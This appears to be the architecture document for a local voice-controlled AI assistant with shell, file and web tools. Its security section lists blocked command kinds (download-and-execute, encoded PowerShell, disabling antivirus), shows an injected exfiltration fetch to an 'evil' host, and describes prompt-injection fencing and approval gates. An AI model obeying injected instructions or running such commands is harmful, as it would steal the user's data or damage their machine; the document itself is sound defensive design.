# Architecture

## Overview

Two processes on one machine:

```text
┌──────────────────────────── Desktop shell (Tauri, Rust) ────────────────────────────┐
│  owns the API token · starts/stops the backend · no filesystem or shell plugins      │
│ ┌─────────────────────────────── WebView (React) ─────────────────────────────────┐ │
│ │  Orb · Waveform · Transcript · Telemetry · Task log · Approvals · Settings       │ │
│ │  Mic capture → VAD → 16 kHz WAV            Sentence buffer → speech queue         │ │
│ └───────────────┬──────────────────────────────────────────────┬─────────────────┘ │
└─────────────────┼──────────────────────────────────────────────┼───────────────────┘
        REST (Bearer token)                              WebSocket /ws (events)
┌─────────────────┴──────────────────────────────────────────────┴───────────────────┐
│                         Backend (Python, FastAPI) — 127.0.0.1 only                    │
│                                                                                       │
│   api/        REST + conversation socket, auth, host/origin checks                    │
│   agent/      agent loop: model turn → tool calls → results → next turn               │
│   llm/        router ─► Anthropic │ OpenAI-compatible (OpenAI, Gemini, Ollama) │ offline│
│   tools/      registry ─► system · files · apps · shell · web · memory · plan          │
│   security/   command validator · permission policy · approvals · path policy ·        │
│               untrusted-content fencing · credential store                             │
│   memory/     SQLite: conversations · memories (FTS5) · audit · settings               │
│   voice/      STT (faster-whisper │ hosted)   TTS (Piper │ hosted │ OS voice)          │
└───────────────────────────────────────────────────────────────────────────────────────┘
```

Why this split:

- **Python backend** because the automation, speech and ML ecosystem lives there (psutil,
  faster-whisper, Piper, PowerShell/WSL subprocesses).
- **Tauri shell** for a small native window (WebView2 on Windows) instead of shipping a browser.
- **A local HTTP/WebSocket boundary** keeps the UI replaceable and makes the backend testable on
  its own. The same backend can later serve a tray app, a CLI or another device.

## Request lifecycle

1. The user holds `Space`. `MicRecorder` captures audio; an energy-based detector ends the clip
   on silence. The clip is resampled to 16 kHz mono WAV and posted to `/api/voice/transcribe`.
2. The transcript is sent over the WebSocket as `user_message`.
3. `ModelRouter` picks a provider and a tier. Short single-action requests go to the fast model,
   analysis and multi-step requests to the smart one (`llm/router.py: classify_complexity`).
4. `Agent.run_turn` builds the prompt: a stable persona (cacheable) plus a per-request context
   block with the time, machine facts and retrieved memories.
5. The provider streams. Text deltas are forwarded as `text_delta` events; the UI splits them
   into sentences and starts speaking the first sentence while the rest is still arriving.
6. If the model requests tools, each call goes through the [safety pipeline](#security-model),
   runs, and its result is appended to the conversation. The loop repeats (up to
   `JARVIS_MAX_AGENT_STEPS`) until the model answers without tools.
7. The reply is persisted; a `final` event closes the turn.

A new `user_message` or a `cancel` interrupts the running turn (barge-in): the task is cancelled,
pending approvals are dropped, any running subprocess is killed.

### Answering, planning, acting

The loop distinguishes the three by what the model does, not by a classifier:

- **Answering**: the model replies with text only.
- **Acting**: the model emits a tool call; the loop executes it and continues.
- **Planning**: for multi-step work the model first calls `set_plan`, which renders the plan in
  the UI and is updated as steps complete. Planning is a tool, so it works the same on every
  provider and is visible in the audit trail.

## Provider abstraction

`llm/base.py` defines the only types the agent loop knows: a neutral message list, `ToolCall`,
`TextDelta` and a final `Completion`. Each adapter translates to one wire format.

| Adapter | Serves | Notes |
| --- | --- | --- |
| `anthropic_provider.py` | Claude | Official SDK, streaming, prompt caching on the stable system prompt, effort per tier, native turns replayed verbatim so thinking blocks stay valid, server-side refusal fallback on models that support it |
| `openai_compat.py` | OpenAI, Gemini, Ollama | One Chat Completions implementation; only base URL, key and model differ |
| `offline.py` | No model | Pattern-matched intents mapped to tools; used when nothing is configured |

Adding a provider means implementing one `stream()` method and registering it in `router.py`.

## Tool registry

A tool is a `Tool` record: name, description, JSON Schema, static risk, async handler, and
optionally a per-call risk assessor and a human-readable summary for approval prompts.

```python
@registry.tool(
    name="list_processes",
    description="The processes using the most CPU or memory right now.",
    parameters={"properties": {"limit": {"type": "integer", "minimum": 1, "maximum": 30}}},
    risk=Risk.SAFE,
    category="system",
)
async def list_processes(args, ctx): ...
```

Registering a tool is all it takes: the agent offers it to the model, the policy gates it, the
audit trail records it and the Settings UI lists it with a permission switch. Tool modules expose
`register(registry)`; that is the plugin seam for Phase 4.

## WebSocket protocol

Client → server: `auth {token}` (must be first), `user_message {text, conversation_id?}`, `approval_response {id, approved}`,
`cancel`, `ping`.

Server → client:

| Event | Meaning |
| --- | --- |
| `ready` | Socket authenticated |
| `turn_start` | Provider, model and tier chosen for this turn |
| `state` | `thinking`, `executing`, `responding`, `idle` |
| `text_delta` | Streamed reply text |
| `plan` | The current multi-step plan |
| `tool_start` / `tool_end` | A tool call and its outcome (`ok`, `error`, `denied`, `blocked`) |
| `approval_request` / `approval_expired` | A call is waiting for the user |
| `memory_updated` | Memories changed |
| `final` | Turn complete, with the full reply |
| `error`, `cancelled` | Turn ended early |

## Security model

Threats considered: a model that proposes a harmful action (by mistake or because it was
manipulated), hostile content in web pages and documents, other local software or web pages
trying to drive the backend, and leakage of API keys.

**Every tool call passes these gates, in order** (`agent/orchestrator.py: _execute`):

1. **Existence and schema.** Unknown tools and arguments that fail JSON Schema validation are
   returned to the model as errors; nothing runs.
2. **Risk assessment.** Each tool has a static risk (`safe`, `moderate`, `high`). `run_command`
   refines it per call with `security/commands.py`:
   - *blocked*: recursive deletes of roots or drives, disk formatting, registry hive deletes,
     disabling antivirus, download-and-execute pipelines, encoded PowerShell payloads. Never run.
   - *destructive*: deleting, moving, overwriting, killing processes, shutting down, installing
     software, elevating, pushing or rewriting git history, sending data. Always asks.
   - *read-only*: a conservative allowlist (`dir`, `git status`, `Get-Process | Sort-Object …`)
     with no shell metacharacters. May run without a prompt.
   - everything else: high risk, asks.

   `open_application` is assessed too: launching an interpreter with arguments
   (`powershell -Command …`, `cmd /c …`, `python -c …`) or a program by path is command
   execution under another name, so it is treated as high risk and its arguments go through the
   same validator.
3. **Permission policy** (`security/policy.py`):

   | Situation | Result |
   | --- | --- |
   | Blocked by the validator, or the tool is set to *Never* | Refused |
   | Destructive | Asks, even if the tool is set to *Always allow* |
   | Turn is tainted and the call is not read-only | Asks |
   | Tool set to *Always allow* / *Always ask* | As set |
   | Default | `safe` and `moderate` run, `high` asks |

4. **Human approval.** The UI shows the exact command or action. Deny is the default focus and
   the `Esc` key; there is no keyboard shortcut for allow. Requests time out as a denial.
5. **Execution** with a timeout, bounded output, and a child environment stripped of anything
   that looks like a credential.
6. **Audit.** Tool, arguments, risk, decision, outcome and duration are written to SQLite and
   shown under Settings → Audit trail.

**Prompt injection.** Content from web pages and files is never trusted:

- It is wrapped in an `<untrusted_content>` fence carrying a random nonce, so the content cannot
  forge the closing tag, and the system prompt states that fenced text is data.
- Common injection phrasings are detected and flagged to the model and the user.
- Reading such content **taints the turn**: from then on every action beyond read-only needs
  approval. This is the structural defence; it holds even if the model is fooled, and it closes
  the exfiltration path (an injected "fetch `https://evil/?data=…`" has to get past the user).
- `fetch_url` refuses loopback, link-local and private addresses and re-validates every redirect,
  so the assistant cannot be steered at local services or cloud metadata endpoints.
- Saving a memory is `moderate`, so tainted turns cannot silently plant instructions for later.

**The local API.** The backend can run commands, so it is locked down:

- Binds to `127.0.0.1` only.
- Every route except `/api/health` requires a random bearer token. The token lives in the user's
  data directory; the Tauri shell reads it and hands it to the UI at runtime. On the WebSocket it
  is sent as the first message, never in the URL, so it cannot leak into logs.
- The backend exits on its own if the shell that started it dies, so a crashed app never leaves
  a command-capable server behind.
- `Host` must be loopback (defeats DNS rebinding) and WebSocket `Origin` must be the app's.
  CORS allows only the app's origins.
- The Tauri window has a strict CSP and no filesystem, shell or HTTP plugin permissions.

**Secrets.** API keys are stored with `keyring` (Windows Credential Manager, macOS Keychain,
Secret Service). The API can set and delete keys but never returns them. Environment variables
are supported for development.

**Files.** File tools are read-only, confined to the home folder plus `JARVIS_ALLOWED_ROOTS`,
and refuse credential material (`.ssh`, `.aws`, `.env`, key files, browser credential stores,
Jarvis's own data directory).

**Privacy.** Audio is captured only during push-to-talk and is not stored. Conversations,
memories and the audit trail stay in a local SQLite file. Only request text and tool results go
to the selected model provider; with Ollama or offline mode nothing leaves the machine.

Known limits: the command validator is pattern-based and conservative, not a sandbox; an
approved command runs with the user's privileges. The private-address check in `fetch_url`
resolves the host before connecting, so it does not defend against a DNS answer that changes
between the check and the request. Approval is the control that matters, which is
why it cannot be bypassed by configuration for destructive actions.

## Data model

SQLite at `%LOCALAPPDATA%\Jarvis\jarvis.db`:

| Table | Purpose |
| --- | --- |
| `conversations`, `messages` | Conversation history (user and assistant text) |
| `memories` + `memories_fts` | Long-term memories by category (`preference`, `fact`, `project`, `application`, `instruction`, `recurring_task`) with FTS5/BM25 retrieval |
| `audit` | Every attempted tool call |
| `settings` | Provider choice, per-tool permissions, privacy switches |

Retrieval per request: all standing preferences and instructions, plus the best keyword matches
for the request. Vector embeddings are a planned, optional addition (see the roadmap).

## Implementation milestones

| Milestone | Scope | State |
| --- | --- | --- |
| M1 Core services | Config, SQLite store, secrets, logging | Done |
| M2 Safety layer | Tool registry, command validator, permission policy, approvals, audit, injection defences | Done |
| M3 Reasoning | Provider adapters, router, agent loop, planning tool | Done |
| M4 Tools | System, files, apps, shell (PowerShell/cmd/WSL/bash), web, memory | Done |
| M5 Voice | Push-to-talk, VAD, STT engines, streamed TTS, barge-in | Done |
| M6 Interface | Dashboard, approvals, settings, Tauri shell | Done |
| M7 Packaging | PyInstaller backend bundle, Tauri installer script, CI | Scripted; installer not yet built on Windows |
| Phase 2+ | See [ROADMAP.md](ROADMAP.md) | Planned |
